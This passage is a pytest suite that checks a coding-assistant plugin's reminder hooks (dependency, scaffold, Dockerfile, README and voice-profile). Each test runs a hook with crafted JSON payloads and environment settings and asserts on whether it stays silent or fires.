"""Subprocess tests for the bundled shell hooks.

Each hook is run as `bash plugins/dev-hooks/hooks/scripts/<name>.sh` with a crafted stdin payload / cwd /
environment, asserting on exit code and that stdout is empty (silent) or valid JSON. Both
the silent-gate path and the firing path are exercised for every hook.
"""

import json
import os
import random
import re
import shutil
import subprocess
import sys
import time
from pathlib import Path

import pytest
from conftest import (
    DEV_HOOKS,
    HOOKS,
    THINKING_HOOKS,
    WRITING,
    WRITING_HOOKS,
    init_git_repo,
    make_transcript,
    requires_jq,
    requires_python3,
)

pytestmark = requires_jq


def base_env(**overrides):
    env = os.environ.copy()
    for key, value in overrides.items():
        if value is None:
            env.pop(key, None)
        else:
            env[key] = value
    return env


def run_hook(name, *, stdin="", cwd=None, env=None, scripts=HOOKS, args=()):
    return subprocess.run(
        ["bash", str(scripts / name), *args],
        input=stdin,
        cwd=str(cwd) if cwd else None,
        env=env,
        capture_output=True,
        text=True,
    )


def assert_json_with(stdout, needle):
    payload = json.loads(stdout)
    assert needle in json.dumps(payload)
    return payload


def stop_blocked(r):
    """True when a Stop hook blocked the stop so Claude keeps working: exit 0 with
    `{"decision": "block", "reason": …}`. Never `continue: false`, which halts Claude
    entirely instead of letting it act on the reason."""
    if r.returncode != 0 or not r.stdout.strip():
        return False
    out = json.loads(r.stdout)
    assert "continue" not in out, out
    return out.get("decision") == "block" and bool(out.get("reason"))


def stop_allowed(r):
    """True when a Stop hook let the stop proceed: exit 0 and no block. Unlike
    `not stop_blocked(r)`, a crashing hook does not count as silent."""
    return r.returncode == 0 and not stop_blocked(r)


def _wrote_all(root):
    """Write calls for every file under `root`, as a session that wrote them all leaves in
    its transcript. The "this session's work" Stop hooks count only files the session's own
    tool calls wrote; this lets a test reach the logic it is about.
    tests/test_session_scope.py covers the scope itself."""
    root = Path(root)
    return [
        json.dumps(
            {
                "message": {
                    "content": [
                        {
                            "type": "tool_use",
                            "name": "Write",
                            "input": {"file_path": str(p)},
                        }
                    ]
                }
            }
        )
        for p in sorted(root.rglob("*"))
        if p.is_file() and ".git" not in p.relative_to(root).parts
    ]


def _own_payload(root, started="2000-01-01T00:00:00.000Z"):
    """A Stop payload whose transcript wrote every file under `root` (see _wrote_all)."""
    transcript = Path(root).parent / f"{Path(root).name}-own.jsonl"
    lines = [json.dumps({"timestamp": started}), *_wrote_all(root)]
    transcript.write_text("\n".join(lines) + "\n")
    return json.dumps({"transcript_path": str(transcript)})


# ── dev-env-reminder.sh ─────────────────────────────────────────────────────────────
def test_dev_env_reminder_silent_outside_git(tmp_path):
    r = run_hook("dev-env-reminder.sh", stdin=json.dumps({"cwd": str(tmp_path)}))
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_dev_env_reminder_silent_when_opted_out(tmp_path):
    init_git_repo(tmp_path)
    r = run_hook(
        "dev-env-reminder.sh",
        stdin=json.dumps({"cwd": str(tmp_path)}),
        env=base_env(DEV_HOOKS_DEVENV_OWNED="false"),
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


@pytest.mark.parametrize("doc", ["CLAUDE.md", ".claude/CLAUDE.md", "AGENTS.md"])
def test_dev_env_reminder_silent_with_skip_marker(tmp_path, doc):
    # The checker accepts AGENTS.md for CLAUDE.md, so the opt-out marker counts there too: a
    # repo whose AGENTS.md forbids a CLAUDE.md had no file to put it in.
    init_git_repo(tmp_path)
    (tmp_path / "foo.sh").write_text("#!/bin/bash\necho hi\n")  # makes it applicable
    (tmp_path / doc).parent.mkdir(exist_ok=True)
    (tmp_path / doc).write_text("# Instructions\n\n<!-- dev-env: skip -->\n")
    r = run_hook(
        "dev-env-reminder.sh",
        stdin=json.dumps({"cwd": str(tmp_path)}),
        env=base_env(DEV_HOOKS_DEVENV_OWNED="true", CLAUDE_PLUGIN_ROOT=str(DEV_HOOKS)),
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_dev_env_reminder_fires_on_needs_setup(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "foo.sh").write_text("#!/bin/bash\necho hi\n")  # makes it applicable
    r = run_hook(
        "dev-env-reminder.sh",
        stdin=json.dumps({"cwd": str(tmp_path)}),
        env=base_env(DEV_HOOKS_DEVENV_OWNED="true", CLAUDE_PLUGIN_ROOT=str(DEV_HOOKS)),
    )
    assert r.returncode == 0
    assert_json_with(r.stdout, "[dev-env]")


def test_dev_env_reminder_auto_detects_local_git_user(tmp_path):
    # No ownership override and no hardcoded owner/email: the hook treats the repo as the
    # user's when the local `git config user.email` authored (nearly) all recent commits.
    # This is the generic path — it must work for any user, not a baked-in identity.
    run = init_git_repo(tmp_path, email="dev@example.com", name="Dev")
    (tmp_path / "foo.sh").write_text("#!/bin/bash\necho hi\n")  # makes it applicable
    run("add", "-A")
    run("commit", "-q", "-m", "init")
    r = run_hook(
        "dev-env-reminder.sh",
        stdin=json.dumps({"cwd": str(tmp_path)}),
        env=base_env(
            DEV_HOOKS_DEVENV_OWNED=None,
            DEV_HOOKS_DEVENV_OWNERS=None,
            DEV_HOOKS_DEVENV_EMAIL=None,
            CLAUDE_PLUGIN_ROOT=str(DEV_HOOKS),
        ),
    )
    assert r.returncode == 0
    msg = json.dumps(assert_json_with(r.stdout, "[dev-env]"))
    assert "the user" in msg
    assert "Mick" not in msg


def test_dev_env_reminder_silent_for_other_users_commits(tmp_path):
    # Commits belong to a different email than the local git user, no remote, no override →
    # not the user's repo → silent. Proves the heuristic compares against the local
    # git user.email rather than any hardcoded identity.
    run = init_git_repo(tmp_path, email="dev@example.com", name="Dev")
    (tmp_path / "foo.sh").write_text("#!/bin/bash\necho hi\n")
    run("add", "-A")
    run("-c", "user.email=someone-else@example.com", "commit", "-q", "-m", "init")
    r = run_hook(
        "dev-env-reminder.sh",
        stdin=json.dumps({"cwd": str(tmp_path)}),
        env=base_env(
            DEV_HOOKS_DEVENV_OWNED=None,
            DEV_HOOKS_DEVENV_OWNERS=None,
            DEV_HOOKS_DEVENV_EMAIL=None,
            CLAUDE_PLUGIN_ROOT=str(DEV_HOOKS),
        ),
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# ── latest-deps-reminder.sh ─────────────────────────────────────────────────────────
def test_latest_deps_gemfile_nudges_docs(tmp_path):
    env = base_env(TMPDIR=str(tmp_path), DEV_HOOKS_LATEST_DEPS=None)
    payload = json.dumps(
        {"tool_input": {"file_path": str(tmp_path / "Gemfile")}, "session_id": "g1"}
    )
    r = run_hook("latest-deps-reminder.sh", stdin=payload, env=env)
    assert r.returncode == 0
    assert_json_with(r.stdout, "README.md")
    assert_json_with(r.stdout, "CLAUDE.md")


def test_latest_deps_lockfile_omits_docs_nudge(tmp_path):
    env = base_env(TMPDIR=str(tmp_path), DEV_HOOKS_LATEST_DEPS=None)
    payload = json.dumps(
        {"tool_input": {"file_path": str(tmp_path / "uv.lock")}, "session_id": "l1"}
    )
    r = run_hook("latest-deps-reminder.sh", stdin=payload, env=env)
    assert r.returncode == 0
    # Lockfiles are regenerated, not where versions are authored → no docs trailer.
    assert "README.md" not in r.stdout
    assert "Regenerate" in r.stdout or "regenerate" in r.stdout


def test_latest_deps_silent_for_non_manifest(tmp_path):
    env = base_env(TMPDIR=str(tmp_path), DEV_HOOKS_LATEST_DEPS=None)
    payload = json.dumps(
        {"tool_input": {"file_path": str(tmp_path / "README.md")}, "session_id": "s2"}
    )
    r = run_hook("latest-deps-reminder.sh", stdin=payload, env=env)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# ── scaffold-reminder.sh ────────────────────────────────────────────────────────────
def _scaffold_payload(tmp_path, name="Gemfile", tool="Write"):
    return json.dumps(
        {
            "tool_name": tool,
            "tool_input": {"file_path": str(tmp_path / name)},
            "session_id": "sc1",
        }
    )


def _run_scaffold(tmp_path, payload):
    return run_hook(
        "scaffold-reminder.sh",
        stdin=payload,
        env=base_env(TMPDIR=str(tmp_path), DEV_HOOKS_SCAFFOLD=None),
    )


def test_scaffold_fires_for_untracked_gemfile_in_repo(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "Gemfile").write_text("source 'https://rubygems.org'\n")
    r = _run_scaffold(tmp_path, _scaffold_payload(tmp_path))
    assert r.returncode == 0
    assert_json_with(r.stdout, "rails new")
    # The version-check half of the nudge: use current stable unless the user pinned one.
    assert_json_with(r.stdout, "current stable release")


def test_scaffold_fires_for_rails_application_rb_path(tmp_path):
    # Entrypoint matched on the FILE tail, not just the basename; non-git dir = new.
    r = _run_scaffold(tmp_path, _scaffold_payload(tmp_path, "config/application.rb"))
    assert r.returncode == 0
    assert_json_with(r.stdout, "rails new")


def test_scaffold_silent_for_tracked_manifest(tmp_path):
    run = init_git_repo(tmp_path)
    (tmp_path / "Gemfile").write_text("source 'https://rubygems.org'\n")
    run("add", "Gemfile")  # tracked manifest = existing project, not scaffolding
    r = _run_scaffold(tmp_path, _scaffold_payload(tmp_path))
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_scaffold_silent_for_edit_tool(tmp_path):
    r = _run_scaffold(
        tmp_path, _scaffold_payload(tmp_path, "package.json", tool="Edit")
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_scaffold_silent_for_non_manifest(tmp_path):
    r = _run_scaffold(tmp_path, _scaffold_payload(tmp_path, "foo.py"))
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_scaffold_silent_for_application_rb_outside_config(tmp_path):
    r = _run_scaffold(tmp_path, _scaffold_payload(tmp_path, "lib/application.rb"))
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# ── dockerfile-reminder.sh (also exercises lib/reminder-common.sh) ───────────────────
def test_dockerfile_reminder_fires_for_dockerfile(tmp_path):
    dockerfile = tmp_path / "Dockerfile"
    dockerfile.write_text("FROM alpine:3.20\nRUN echo hi\n")
    payload = json.dumps(
        {"tool_input": {"file_path": str(dockerfile)}, "session_id": "d1"}
    )
    r = run_hook(
        "dockerfile-reminder.sh", stdin=payload, env=base_env(TMPDIR=str(tmp_path))
    )
    assert r.returncode == 0
    assert_json_with(r.stdout, "Order instructions")


def test_dockerfile_reminder_silent_for_non_dockerfile(tmp_path):
    payload = json.dumps(
        {"tool_input": {"file_path": str(tmp_path / "app.py")}, "session_id": "d2"}
    )
    r = run_hook(
        "dockerfile-reminder.sh", stdin=payload, env=base_env(TMPDIR=str(tmp_path))
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# ── readme-reminder.sh (writing plugin; self-contained, no reminder-common.sh) ───────
_GOOD_README = (
    "# My Project\n\n"
    "A tiny tool that does one thing well.\n\n"
    "## Installation\n\n```\npip install myproject\n```\n\n"
    "## Usage\n\n```\n$ myproject run\n```\n\n"
    "## License\n\nMIT\n"
)


def _run_readme(payload, env):
    return run_hook("readme-reminder.sh", stdin=payload, env=env, scripts=WRITING_HOOKS)


@requires_python3
def test_readme_reminder_audits_and_reports_failures(tmp_path):
    # A skeletal README fails the bundled audit (missing install/usage/license sections).
    readme = tmp_path / "README.md"
    readme.write_text("# x\n")
    payload = json.dumps({"tool_input": {"file_path": str(readme)}, "session_id": "r1"})
    r = _run_readme(payload, base_env(TMPDIR=str(tmp_path)))
    assert r.returncode == 0
    assert_json_with(r.stdout, "found failures")
    assert_json_with(r.stdout, "github-readme")


@requires_python3
def test_readme_reminder_reports_pass_for_complete_readme(tmp_path):
    readme = tmp_path / "README.md"
    readme.write_text(_GOOD_README)
    payload = json.dumps({"tool_input": {"file_path": str(readme)}, "session_id": "r2"})
    r = _run_readme(payload, base_env(TMPDIR=str(tmp_path)))
    assert r.returncode == 0
    assert_json_with(r.stdout, "audit passed")
    assert_json_with(r.stdout, "github-readme")


def test_readme_reminder_matches_variant_basename(tmp_path):
    # Case-insensitive, any extension: Readme.rst counts. No audit script for .rst content,
    # but the audit runs on the file regardless and still nudges toward the skill.
    readme = tmp_path / "Readme.rst"
    readme.write_text("project\n=======\n")
    payload = json.dumps({"tool_input": {"file_path": str(readme)}, "session_id": "r3"})
    r = _run_readme(payload, base_env(TMPDIR=str(tmp_path)))
    assert r.returncode == 0
    assert_json_with(r.stdout, "github-readme")


def test_readme_reminder_silent_for_non_readme(tmp_path):
    for name in ("docs.md", "CONTRIBUTING.md", "readme_notes.py"):
        f = tmp_path / name
        f.write_text("# not a readme\n")
        payload = json.dumps({"tool_input": {"file_path": str(f)}, "session_id": "r4"})
        r = _run_readme(payload, base_env(TMPDIR=str(tmp_path)))
        assert r.returncode == 0
        assert r.stdout.strip() == "", name


def test_readme_reminder_silent_when_opted_out(tmp_path):
    readme = tmp_path / "README.md"
    readme.write_text("# x\n")
    payload = json.dumps({"tool_input": {"file_path": str(readme)}, "session_id": "r5"})
    r = _run_readme(payload, base_env(TMPDIR=str(tmp_path), WRITING_README="false"))
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_readme_reminder_fallback_fires_once_when_audit_missing(tmp_path):
    # No audit script available → fall back to the once-per-session-per-file nudge.
    readme = tmp_path / "README.md"
    readme.write_text("# x\n")
    payload = json.dumps({"tool_input": {"file_path": str(readme)}, "session_id": "r6"})
    env = base_env(
        TMPDIR=str(tmp_path), WRITING_README_AUDIT_SCRIPT=str(tmp_path / "nope.py")
    )
    first = _run_readme(payload, env)
    assert first.returncode == 0
    assert_json_with(first.stdout, "You just wrote README.md")
    # Marker now exists → second call for the same session/file stays silent.
    second = _run_readme(payload, env)
    assert second.returncode == 0
    assert second.stdout.strip() == ""


# ── voice-reminder.sh (writing plugin; self-contained, no reminder-common.sh) ────────
_DEFAULT_RULES = (
    WRITING / "skills" / "voice-profile" / "references" / "default-rules.md"
)


def _run_voice(payload, env):
    return run_hook("voice-reminder.sh", stdin=payload, env=env, scripts=WRITING_HOOKS)


def _voice_repo(tmp_path):
    """A repo whose .claude/voice_profile.md is the shipped default-rules profile."""
    claude = tmp_path / ".claude"
    claude.mkdir()
    (claude / "voice_profile.md").write_text(_DEFAULT_RULES.read_text())
    return tmp_path


@requires_python3
def test_voice_reminder_flags_banned_words(tmp_path):
    repo = _voice_repo(tmp_path)
    doc = repo / "draft.md"
    doc.write_text("This is the cleanest design.\n")
    payload = json.dumps({"tool_input": {"file_path": str(doc)}, "cwd": str(repo)})
    r = _run_voice(payload, base_env(HOME=str(tmp_path)))
    assert r.returncode == 0
    assert_json_with(r.stdout, "flagged banned words")
    assert_json_with(r.stdout, "voice-profile")


@requires_python3
def test_voice_reminder_silent_on_clean_prose(tmp_path):
    repo = _voice_repo(tmp_path)
    doc = repo / "draft.md"
    doc.write_text("This is a solid design that rescales the metric.\n")
    payload = json.dumps({"tool_input": {"file_path": str(doc)}, "cwd": str(repo)})
    r = _run_voice(payload, base_env(HOME=str(tmp_path)))
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_voice_reminder_silent_without_profile(tmp_path):
    # No profile anywhere (HOME has none, cwd has none) → opt-in posture stays silent.
    doc = tmp_path / "draft.md"
    doc.write_text("This is the cleanest design.\n")
    payload = json.dumps({"tool_input": {"file_path": str(doc)}, "cwd": str(tmp_path)})
    r = _run_voice(payload, base_env(HOME=str(tmp_path / "nohome")))
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_voice_reminder_silent_for_non_prose(tmp_path):
    repo = _voice_repo(tmp_path)
    code = repo / "script.py"
    code.write_text("clean = 'the cleanest'\n")
    payload = json.dumps({"tool_input": {"file_path": str(code)}, "cwd": str(repo)})
    r = _run_voice(payload, base_env(HOME=str(tmp_path)))
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_voice_reminder_silent_when_opted_out(tmp_path):
    repo = _voice_repo(tmp_path)
    doc = repo / "draft.md"
    doc.write_text("This is the cleanest design.\n")
    payload = json.dumps({"tool_input": {"file_path": str(doc)}, "cwd": str(repo)})
    r = _run_voice(payload, base_env(HOME=str(tmp_path), WRITING_VOICE="false"))
    assert r.returncode == 0
    assert r.stdout.strip() == ""


@requires_python3
def test_voice_reminder_honors_env_profile_override(tmp_path):
    # $WRITING_VOICE_PROFILE wins over the lookup paths, and .mdx/.txt/.tex count as prose.
    profile = tmp_path / "custom_profile.md"
    profile.write_text("## Banned words\n\n- `foobar` -> something else\n")
    doc = tmp_path / "note.txt"
    doc.write_text("the foobar appears here\n")
    payload = json.dumps({"tool_input": {"file_path": str(doc)}, "cwd": str(tmp_path)})
    r = _run_voice(
        payload, base_env(HOME=str(tmp_path), WRITING_VOICE_PROFILE=str(profile))
    )
    assert r.returncode == 0
    assert_json_with(r.stdout, "foobar")


@requires_python3
def test_voice_reminder_scans_html_webcopy(tmp_path):
    # Webcopy in an .html file counts as prose now — the audit still fires on banned words.
    repo = _voice_repo(tmp_path)
    page = repo / "landing.html"
    page.write_text("<h1>This is the cleanest design.</h1>\n")
    payload = json.dumps({"tool_input": {"file_path": str(page)}, "cwd": str(repo)})
    r = _run_voice(payload, base_env(HOME=str(tmp_path)))
    assert r.returncode == 0
    assert_json_with(r.stdout, "voice-profile")


# ── voice-prewrite-reminder.sh (writing plugin; PreToolUse) ─────────────────────────
def _run_prewrite(payload, env):
    return run_hook(
        "voice-prewrite-reminder.sh", stdin=payload, env=env, scripts=WRITING_HOOKS
    )


def _prewrite_payload(tmp_path, name="post.md", session="s1"):
    return json.dumps(
        {
            "cwd": str(tmp_path),
            "session_id": session,
            "tool_input": {"file_path": str(tmp_path / name)},
        }
    )


def test_voice_prewrite_fires_before_writing_prose(tmp_path):
    # The point of this hook: it fires on the file about to be written, so the profile is
    # in context for the FIRST draft rather than patched in afterwards.
    _voice_repo(tmp_path)
    r = _run_prewrite(_prewrite_payload(tmp_path), base_env(TMPDIR=str(tmp_path)))
    assert r.returncode == 0
    payload = assert_json_with(r.stdout, "voice_profile.md")
    assert payload["hookSpecificOutput"]["hookEventName"] == "PreToolUse"
    # Advisory only — no permission decision, so the write proceeds normally.
    assert "permissionDecision" not in payload["hookSpecificOutput"]


def test_voice_prewrite_silent_without_profile(tmp_path):
    r = _run_prewrite(
        _prewrite_payload(tmp_path),
        base_env(TMPDIR=str(tmp_path), HOME=str(tmp_path), WRITING_VOICE_PROFILE=None),
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_voice_prewrite_silent_for_code(tmp_path):
    _voice_repo(tmp_path)
    r = _run_prewrite(
        _prewrite_payload(tmp_path, name="app.py"), base_env(TMPDIR=str(tmp_path))
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_voice_prewrite_fires_once_per_session(tmp_path):
    _voice_repo(tmp_path)
    env = base_env(TMPDIR=str(tmp_path))
    assert _run_prewrite(_prewrite_payload(tmp_path), env).stdout.strip() != ""
    assert _run_prewrite(_prewrite_payload(tmp_path), env).stdout.strip() == ""


def test_voice_prewrite_silent_when_opted_out(tmp_path):
    _voice_repo(tmp_path)
    r = _run_prewrite(
        _prewrite_payload(tmp_path),
        base_env(TMPDIR=str(tmp_path), WRITING_VOICE="false"),
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


@pytest.mark.parametrize(
    "name", ["page.html", "show.html.erb", "hero.liquid", "doc.rst"]
)
def test_voice_prewrite_covers_markup_and_templates(tmp_path, name):
    # Webcopy and Rails views carry the sentences a reader reads; they were the gap.
    _voice_repo(tmp_path)
    r = _run_prewrite(
        _prewrite_payload(tmp_path, name=name), base_env(TMPDIR=str(tmp_path))
    )
    assert r.stdout.strip() != ""


# ── voice-stop-reminder.sh (writing plugin; Stop) ───────────────────────────────────
def _run_voice_stop(payload, env):
    return run_hook(
        "voice-stop-reminder.sh", stdin=payload, env=env, scripts=WRITING_HOOKS
    )


def _voice_write_block(path):
    return json.dumps(
        {
            "message": {
                "content": [
                    {
                        "type": "tool_use",
                        "name": "Write",
                        "input": {"file_path": str(path)},
                    }
                ]
            }
        }
    )


_VOICE_SKILL_BLOCK = json.dumps(
    {
        "message": {
            "content": [
                {"type": "tool_use", "input": {"skill": "writing:voice-profile"}}
            ]
        }
    }
)


def _voice_stop_payload(tmp_path, lines, session="s1"):
    # First line mirrors a real transcript's skill_listing, which names every installed
    # skill — a hook that greps for "voice-profile" instead of walking tool_use blocks
    # would see a match here and go silent in every session.
    listing = json.dumps(
        {
            "timestamp": "2000-01-01T00:00:00.000Z",
            "attachment": {
                "type": "skill_listing",
                "content": "writing:voice-profile: Use when drafting prose in a voice",
            },
        }
    )
    transcript = tmp_path / "t.jsonl"
    transcript.write_text("\n".join([listing, *lines]) + "\n")
    return json.dumps(
        {
            "cwd": str(tmp_path),
            "session_id": session,
            "transcript_path": str(transcript),
        }
    )


def test_voice_stop_blocks_when_prose_written_without_skill(tmp_path):
    _voice_repo(tmp_path)
    payload = _voice_stop_payload(tmp_path, [_voice_write_block(tmp_path / "post.md")])
    r = _run_voice_stop(payload, base_env(TMPDIR=str(tmp_path)))
    assert stop_blocked(r)
    assert_json_with(r.stdout, "[voice-stop-reminder]")


def test_voice_stop_silent_when_skill_ran(tmp_path):
    _voice_repo(tmp_path)
    payload = _voice_stop_payload(
        tmp_path, [_voice_write_block(tmp_path / "post.md"), _VOICE_SKILL_BLOCK]
    )
    r = _run_voice_stop(payload, base_env(TMPDIR=str(tmp_path)))
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_voice_stop_silent_when_only_code_written(tmp_path):
    _voice_repo(tmp_path)
    payload = _voice_stop_payload(tmp_path, [_voice_write_block(tmp_path / "app.py")])
    r = _run_voice_stop(payload, base_env(TMPDIR=str(tmp_path)))
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_voice_stop_does_not_loop_on_unchanged_prose(tmp_path):
    # Fires once, then stays silent while nothing more is written — otherwise Stop loops.
    _voice_repo(tmp_path)
    env = base_env(TMPDIR=str(tmp_path))
    payload = _voice_stop_payload(tmp_path, [_voice_write_block(tmp_path / "post.md")])
    assert stop_blocked(_run_voice_stop(payload, env))
    assert stop_allowed(_run_voice_stop(payload, env))


def test_voice_stop_reasks_when_more_prose_written(tmp_path):
    _voice_repo(tmp_path)
    env = base_env(TMPDIR=str(tmp_path))
    first = _voice_stop_payload(tmp_path, [_voice_write_block(tmp_path / "a.md")])
    assert stop_blocked(_run_voice_stop(first, env))
    second = _voice_stop_payload(
        tmp_path,
        [_voice_write_block(tmp_path / "a.md"), _voice_write_block(tmp_path / "b.md")],
    )
    assert stop_blocked(_run_voice_stop(second, env))


def test_voice_stop_nudges_are_bounded(tmp_path):
    # A Claude that cannot apply the profile must still be able to stop.
    _voice_repo(tmp_path)
    env = base_env(TMPDIR=str(tmp_path))
    codes = []
    for i in range(5):
        lines = [_voice_write_block(tmp_path / f"f{j}.md") for j in range(i + 1)]
        codes.append(
            stop_blocked(_run_voice_stop(_voice_stop_payload(tmp_path, lines), env))
        )
    assert codes == [True, True, True, False, False]


@pytest.mark.parametrize(
    "name",
    ["plugins/x/skills/y/SKILL.md", "README.md", "CLAUDE.md", "plans/notes.md"],
)
def test_voice_stop_ignores_repo_scaffolding(tmp_path, name):
    """This is the only blocking voice hook, and a global ~/.claude/voice_profile.md makes
    it apply to every repo. Counting a SKILL.md or CHANGELOG as prose would refuse to end
    three ordinary coding sessions out of three."""
    _voice_repo(tmp_path)
    payload = _voice_stop_payload(tmp_path, [_voice_write_block(tmp_path / name)])
    r = _run_voice_stop(payload, base_env(TMPDIR=str(tmp_path)))
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_voice_stop_still_fires_for_real_prose_beside_scaffolding(tmp_path):
    _voice_repo(tmp_path)
    payload = _voice_stop_payload(
        tmp_path,
        [
            _voice_write_block(tmp_path / "plugins/x/skills/y/SKILL.md"),
            _voice_write_block(tmp_path / "blog/launch-post.md"),
        ],
    )
    r = _run_voice_stop(payload, base_env(TMPDIR=str(tmp_path)))
    assert stop_blocked(r)
    # Only the blog post counted.
    assert "wrote 1 prose file" in r.stdout


@pytest.mark.parametrize(
    "path",
    ["/tmp/claude-1000/sess/scratchpad/msg.txt", "work/scratchpad/draft.md"],
)
def test_voice_prewrite_ignores_scratch_and_git_paths(tmp_path, path):
    """Commit messages are written to a scratchpad file, and Mick's CLAUDE.md puts "code or
    commit messages" outside the voice profile's scope. The hook fired on one of its own
    commit messages before this gate existed. The gate keys on that directory, not on a /tmp
    prefix: a checkout can live under /tmp — every fixture here does — and excluding it
    would silence the hook on real prose. (Git's own COMMIT_EDITMSG needs no entry; it has
    no prose extension, so voice_is_prose_file rejects it first.)"""
    _voice_repo(tmp_path)
    payload = json.dumps(
        {
            "cwd": str(tmp_path),
            "session_id": f"s-{abs(hash(path))}",
            "tool_input": {"file_path": path},
        }
    )
    r = _run_prewrite(payload, base_env(TMPDIR=str(tmp_path)))
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_voice_stop_ignores_scratch_paths(tmp_path):
    _voice_repo(tmp_path)
    payload = _voice_stop_payload(
        tmp_path, [_voice_write_block("/tmp/claude-1000/sess/scratchpad/msg.txt")]
    )
    r = _run_voice_stop(payload, base_env(TMPDIR=str(tmp_path)))
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_voice_prewrite_ignores_repo_scaffolding(tmp_path):
    _voice_repo(tmp_path)
    r = _run_prewrite(
        _prewrite_payload(tmp_path, name="SKILL.md"), base_env(TMPDIR=str(tmp_path))
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_voice_stop_silent_without_profile(tmp_path):
    payload = _voice_stop_payload(tmp_path, [_voice_write_block(tmp_path / "post.md")])
    r = _run_voice_stop(
        payload,
        base_env(TMPDIR=str(tmp_path), HOME=str(tmp_path), WRITING_VOICE_PROFILE=None),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_voice_stop_silent_when_opted_out(tmp_path):
    _voice_repo(tmp_path)
    payload = _voice_stop_payload(tmp_path, [_voice_write_block(tmp_path / "post.md")])
    r = _run_voice_stop(payload, base_env(TMPDIR=str(tmp_path), WRITING_VOICE="false"))
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


# ── voice-intent-reminder.sh (writing plugin; UserPromptSubmit, self-contained) ─────
def _run_voice_intent(payload, env):
    return run_hook(
        "voice-intent-reminder.sh", stdin=payload, env=env, scripts=WRITING_HOOKS
    )


def test_voice_intent_fires_on_writing_prompt_with_profile(tmp_path):
    repo = _voice_repo(tmp_path)
    payload = json.dumps(
        {
            "prompt": "Please write the landing page copy",
            "cwd": str(repo),
            "session_id": "vi1",
        }
    )
    r = _run_voice_intent(
        payload, base_env(HOME=str(tmp_path), TMPDIR=str(tmp_path / "t1"))
    )
    assert r.returncode == 0
    assert_json_with(r.stdout, "voice-profile")


def test_voice_intent_silent_without_profile(tmp_path):
    # Writing prompt but no discoverable profile → opt-in posture stays silent.
    payload = json.dumps(
        {"prompt": "write the blog post", "cwd": str(tmp_path), "session_id": "vi2"}
    )
    r = _run_voice_intent(
        payload, base_env(HOME=str(tmp_path / "nohome"), TMPDIR=str(tmp_path / "t2"))
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_voice_intent_silent_on_non_writing_prompt(tmp_path):
    repo = _voice_repo(tmp_path)
    payload = json.dumps(
        {
            "prompt": "refactor the auth module and fix the failing tests",
            "cwd": str(repo),
            "session_id": "vi3",
        }
    )
    r = _run_voice_intent(
        payload, base_env(HOME=str(tmp_path), TMPDIR=str(tmp_path / "t3"))
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_voice_intent_silent_when_opted_out(tmp_path):
    repo = _voice_repo(tmp_path)
    payload = json.dumps(
        {"prompt": "write the newsletter", "cwd": str(repo), "session_id": "vi4"}
    )
    r = _run_voice_intent(
        payload,
        base_env(
            HOME=str(tmp_path), TMPDIR=str(tmp_path / "t4"), WRITING_VOICE="false"
        ),
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_voice_intent_fires_once_per_session(tmp_path):
    repo = _voice_repo(tmp_path)
    payload = json.dumps(
        {"prompt": "write the tagline", "cwd": str(repo), "session_id": "vi5"}
    )
    env = base_env(HOME=str(tmp_path), TMPDIR=str(tmp_path / "t5"))
    first = _run_voice_intent(payload, env)
    second = _run_voice_intent(payload, env)
    assert_json_with(first.stdout, "voice-profile")
    assert second.stdout.strip() == ""


# Prompts the UserPromptSubmit hooks see that nobody typed, in the shapes the 2026-10-22
# automation review found in the prompt log. Each carries every prompt hook's cue words, so a
# hook that reads past the typed-prompt filter fires on it.
CUES = "build a dashboard table, poke holes in it, then write the newsletter draft"
INJECTED_PROMPTS = [
    f"<task-notification>\n<task-id>b1</task-id>\n<summary>{CUES}</summary>\n</task-notification>",
    f'<agent-message from="a1">\n[Subagent hand-back] The final report.\n{CUES}\n</agent-message>',
    f"[dev-hooks CI watch] owner/repo@abc: CI FAILED. {CUES}",
    f"Here is a note offered by a side agent:\n\n> Heads up · {CUES}\n>\n> **Title**",
    f"<ide_selection>The user selected lines 1 to 5:\n{CUES}</ide_selection>",
    f'I\'d like to send Conal this: <pasted_content id="f0">{CUES}</pasted_content id="f0">',
]


@pytest.mark.parametrize("prompt", INJECTED_PROMPTS)
def test_voice_intent_silent_on_words_nobody_typed(tmp_path, prompt):
    repo = _voice_repo(tmp_path)
    payload = json.dumps({"prompt": prompt, "cwd": str(repo), "session_id": "vi6"})
    r = _run_voice_intent(
        payload, base_env(HOME=str(tmp_path), TMPDIR=str(tmp_path / "t6"))
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


@pytest.mark.parametrize(
    "prompt",
    [
        'rewrite this intro: <pasted_content id="p1">Our product.</pasted_content id="p1">',
        (
            "Here is a note offered by a side agent:\n\n> Heads up · the repo is public\n\n"
            "Can you write that warning into the README?"
        ),
        "<ide_opened_file>The user opened notes.md</ide_opened_file>\nwrite the blog post",
    ],
)
def test_voice_intent_fires_on_typed_words_beside_injected_ones(tmp_path, prompt):
    repo = _voice_repo(tmp_path)
